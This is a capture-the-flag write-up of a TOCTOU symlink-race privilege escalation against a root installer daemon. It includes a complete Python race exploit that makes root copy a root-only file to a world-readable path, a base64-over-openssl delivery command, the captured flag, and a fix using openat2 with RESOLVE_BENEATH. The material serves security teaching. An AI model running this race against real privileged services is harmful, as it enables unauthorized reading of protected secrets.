# Bundlerd TOCTOU — Write-up

- **Flag:** BlackHatIndia{tw0_w4lks_0f_0ne_n4m3_b3at_r00t_4d86b040}
- **Category:** Linux privilege escalation (TOCTOU / symlink race)
- **Challenge:** runc-rs build node (RUNTIME-31337)

## 1. Recon
The service drops you onto a "runc-rs build node" as the unprivileged ctf account. A root daemon, bundlerd, installs layer blobs from an operator-staged bundle into the release tree. It runs as root because the release tree and the operator vault are root-owned, but the staging areas it reads from are world-writable so build accounts can prepare work.

The goal: read the release signing material at vault_root/flag.txt, mode 0400, owned by root. ctf cannot read it; bundlerd can.

Everything needed is on the box and readable:

/opt/pack/ — the RUNTIME-31337 paper trail (advisory, operations note, glossary, exploit-notes)
/etc/bundlerd/installer.conf — this installation's settings
/usr/local/sbin/bundlerd.py — the installer itself (runs as root)
~~~text
# /etc/bundlerd/installer.conf
site_id      = 842dac413ba6328e
queue_dir    = /srv/staging/queue      (drwxrwxrwt)
bundle_root  = /srv/staging/bundles    (drwxrwxrwt)
install_root = /srv/install
status_dir   = /srv/install/status
vault_root   = /root/vault-160e73099a77
max_entries  = 4
max_bytes    = 65536
~~~
The paper trail is misdirection — with the real lesson in plain sight
The advisory/exploit-notes describe a runc-rs container escape: a crafted image plants etc/release.d -> / and the runtime's ensure_dirs() verifies a name, then mkdir()s it again, following the planted symlink to create a directory outside the container root. The glossary names the class: symlink swap — "the verifier sees a directory, the consumer follows a link… classic vector when creation/verification uses two separate walks of the same path."

That container CVE is flavor. But exploit-notes.txt states the generalized shape explicitly, and it is the actual bug:

a privileged process resolves a name an unprivileged process owns, and decides the name is safe;
it then uses THE NAME AGAIN for the real operation.
That is exactly what bundlerd.py does.

## 2. The vulnerability — TOCTOU in bundlerd.py
Installation is split into two passes over the same literal name:

Pass 1 — verify():

~~~python
src = os.path.join(base, entry)          # base = /srv/staging/bundles/<bundle> (literal)
resolved = os.path.realpath(src)         # follow symlinks for the CHECK
if not resolved.startswith(base + os.sep):   # must stay inside the bundle
    reject
st = os.stat(resolved)                    # must be a regular file, <= max_bytes
out.update(state="accepted", src=src, ...) # stores the LITERAL src, not resolved
~~~

Pass 2 — install():

~~~python
fd = os.open(src, os.O_RDONLY)            # re-walks the name, follows symlinks LIVE
data = os.read(fd, self.max_bytes)        # ...as root
# -> written to install_root/<bundle>/<jobid>/<entry>, mode 0644 (world-readable)
~~~

Key observations that make it exploitable:

- No O_NOFOLLOW on the pass-2 source open. The job-file read and destination write use O_NOFOLLOW and prefix checks; this source read is left unguarded.
- verify() validates realpath(src), but install() reopens the raw src string, so the passes can resolve to different files if the name changes between them.
- The daemon publishes a "verified" status between passes, providing a synchronization oracle.
- The backlog note says a build account can submit as fast as it can rename(), hinting to spray jobs.
- Installed files are mode 0644, so anything root copies becomes world-readable.
Note: pointing the bundle directory itself at the vault doesn't work — base is the literal join(bundle_root, bundle) and is never realpath'd, so the startswith(base + os.sep) check defeats a base-level symlink. The swap has to be on the entry (a race), which is the intended path.

## 3. Exploit
Win the check/use window: keep the entry x atomically flipping between a real regular file (so verify() accepts) and a symlink → the vault flag (so install()'s unguarded open follows it as root), while spraying jobs. Every flip is symlink/create at tmp then rename(tmp, src), so src is always exactly one of the two — no ENOENT gap. Any job that verifies the real file but installs the symlink copies the flag to a 0644 file under /srv/install/.

python3 is present on the node, so the whole thing is one script (/tmp/.p.py):

~~~python
import os, json, time, sys, re, threading

CONF = {}
for line in open("/etc/bundlerd/installer.conf"):
    line = line.split("#", 1)[0].strip()
    if "=" in line:
        k, _, v = line.partition("="); CONF[k.strip()] = v.strip()

site_id, queue_dir  = CONF["site_id"], CONF["queue_dir"]
bundle_root         = CONF["bundle_root"]
install_root        = CONF["install_root"]
status_dir, vault   = CONF["status_dir"], CONF["vault_root"]
target = os.path.join(vault, "flag.txt")

bundle = "pwn%d" % os.getpid()
base   = os.path.join(bundle_root, bundle); os.makedirs(base, exist_ok=True)
entry  = "x"; src = os.path.join(base, entry)
open(src, "w").write("placeholder\n")     # start real so an early verify passes

stop = False
def flip():                               # atomically alternate real <-> symlink->vault
    i = 0
    while not stop:
        tmp = src + ".t"
        try: os.remove(tmp)
        except OSError: pass
        try:
            if i & 1:
                os.symlink(target, tmp)
            else:
                fd = os.open(tmp, os.O_WRONLY|os.O_CREAT|os.O_TRUNC, 0o644)
                os.write(fd, b"placeholder\n"); os.close(fd)
            os.rename(tmp, src)           # atomic replace
        except OSError: pass
        i += 1
threading.Thread(target=flip, daemon=True).start()

flagre = re.compile(rb"BlackHatIndia\{[^}]*\}")
def submit(jid):
    tmp = os.path.join(queue_dir, jid + ".tmp")
    json.dump({"site_id": site_id, "bundle": bundle, "entries": [entry]}, open(tmp, "w"))
    os.rename(tmp, os.path.join(queue_dir, jid + ".job"))
def result(jid):
    try: return open(os.path.join(install_root, bundle, jid, entry), "rb").read()
    except OSError: return None

n, start = 0, time.time()
while time.time() - start < 75:
    n += 1; jid = "j%d" % n; submit(jid)
    sp = os.path.join(status_dir, jid + ".json"); t0 = time.time()
    while time.time() - t0 < 1.5:
        try: s = json.load(open(sp)).get("state")
        except Exception: s = None
        if s in ("complete", "error", "rejected"): break
        time.sleep(0.002)
    data = result(jid)
    if data and b"placeholder" not in data:
        m = flagre.search(data)
        print("FLAG:", m.group(0).decode() if m else repr(data[:300])); stop = True; sys.exit(0)
print("no flag after %d attempts" % n)
~~~

Delivered to the node by base64 over the openssl s_client channel (no nc/scp needed):

~~~bash
B64=$(base64 -w0 pwn.py)
{ echo "cat > /tmp/.p.b64 <<'EOF'"; echo "$B64"; echo "EOF";
  echo "base64 -d /tmp/.p.b64 > /tmp/.p.py";
  echo "python3 /tmp/.p.py"; } | openssl s_client -quiet -connect <host>:443
~~~

Result (won on the first job):

~~~text
WROTE 2708 bytes
FLAG: BlackHatIndia{tw0_w4lks_0f_0ne_n4m3_b3at_r00t_4d86b040}
~~~
## 4. Root cause & fix
The bug is not weak validation — it is using a name twice. verify() and install() each independently walk the attacker-owned path string, so a realpath check in pass 1 says nothing about what open resolves in pass 2.

The fix (the same one the vendor advisory adopts for the container CVE) is to stop resolving the name a second time: open the bundle directory once, pin that directory FD, and do every verify-and-install operation relative to it with a single openat2() walk using RESOLVE_BENEATH (or RESOLVE_NO_SYMLINKS). One walk, one descriptor, no swap window — exactly what the flag says: two walks of one name beat root.
